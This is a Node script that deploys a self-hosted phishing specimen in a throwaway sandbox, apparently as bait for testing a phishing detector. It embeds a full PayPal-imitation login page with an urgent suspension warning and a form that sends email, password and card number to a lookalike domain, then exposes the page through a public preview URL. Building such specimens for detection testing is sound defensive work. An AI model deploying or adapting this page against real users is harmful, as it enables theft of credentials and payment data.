/**
 * Stand up a SAFE, self-hosted phishing specimen in a throwaway sandbox: an
 * obvious fake "Verify your PayPal account" login whose password form posts to
 * a mismatched domain. Never test against real phishing URLs.
 *
 * Run from app/:  npm run bait          -> prints BAIT_URL, keeps running
 *                 npm run bait -- kill   -> kills the bait sandbox from state file
 */
import { Sandbox } from "@opencomputer/sdk";
import { readFileSync, writeFileSync } from "node:fs";

const STATE = new URL("../bait-state.json", import.meta.url);
const PORT = 8080;

if (process.argv[2] === "kill") {
  const s = JSON.parse(readFileSync(STATE));
  const sb = await Sandbox.connect(s.sandboxId);
  await sb.kill();
  console.log("bait killed:", s.sandboxId);
  process.exit(0);
}

const PAGE = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>PayPal - Verify your account</title>
<style>
  body{font-family:Arial,Helvetica,sans-serif;background:#f5f7fa;margin:0;color:#2c2e2f}
  .bar{background:#003087;height:60px;display:flex;align-items:center;padding:0 24px}
  .bar b{color:#fff;font-size:22px;font-style:italic}
  .card{max-width:420px;margin:48px auto;background:#fff;border:1px solid #e6e9ec;border-radius:12px;padding:32px}
  h1{font-size:20px}
  .warn{background:#fff4e5;border:1px solid #ffcc80;color:#7a4f00;padding:10px 12px;border-radius:8px;font-size:13px;margin:12px 0}
  input{width:100%;box-sizing:border-box;padding:12px;margin:8px 0;border:1px solid #cbd2d9;border-radius:8px;font-size:15px}
  button{width:100%;background:#0070ba;color:#fff;border:0;padding:13px;border-radius:22px;font-size:16px;font-weight:bold;cursor:pointer}
  .small{font-size:12px;color:#687173;margin-top:14px}
</style></head>
<body>
  <div class="bar"><b>PayPal</b></div>
  <div class="card">
    <h1>Your account has been limited</h1>
    <div class="warn">Urgent: unusual activity was detected. You must verify your identity within 24 hours or your account will be permanently suspended.</div>
    <form method="post" action="https://secure-paypal-verification-account-login.com/collect.php">
      <input type="email" name="email" placeholder="Email address" autocomplete="username">
      <input type="password" name="password" placeholder="Password" autocomplete="current-password">
      <input type="text" name="card" placeholder="Card number (for verification)" autocomplete="cc-number">
      <button type="submit">Log In &amp; Verify</button>
    </form>
    <div class="small">Copyright 1999-2024 PayPal. All rights reserved.</div>
  </div>
</body></html>`;

const SERVE = `import http from "node:http";
const PAGE = ${JSON.stringify(PAGE)};
http.createServer((req,res)=>{res.writeHead(200,{"content-type":"text/html; charset=utf-8"});res.end(PAGE);}).listen(${PORT},()=>console.log("bait up on ${PORT}"));`;

const sb = await Sandbox.create({ timeout: 1800, metadata: { role: "bait-page" } });
console.log("bait sandbox:", sb.sandboxId);
await sb.exec.run(`mkdir -p /home/sandbox/bait`, { timeout: 20 });
await sb.files.write("/home/sandbox/bait/serve.mjs", Buffer.from(SERVE));
await sb.exec.run(`cd /home/sandbox/bait && nohup node serve.mjs > serve.log 2>&1 &`, { timeout: 20 });
await new Promise((r) => setTimeout(r, 2500));
const h = await sb.exec.run(`curl -s -o /dev/null -w '%{http_code}' localhost:${PORT}/`, { timeout: 15 });
console.log("bait local health:", h.stdout.trim());
await sb.createPreviewURL({ port: PORT }).catch(() => {});
const url = `https://${sb.getPreviewDomain(PORT)}/`;
writeFileSync(STATE, JSON.stringify({ sandboxId: sb.sandboxId, url }, null, 2));
console.log("BAIT_URL:", url);
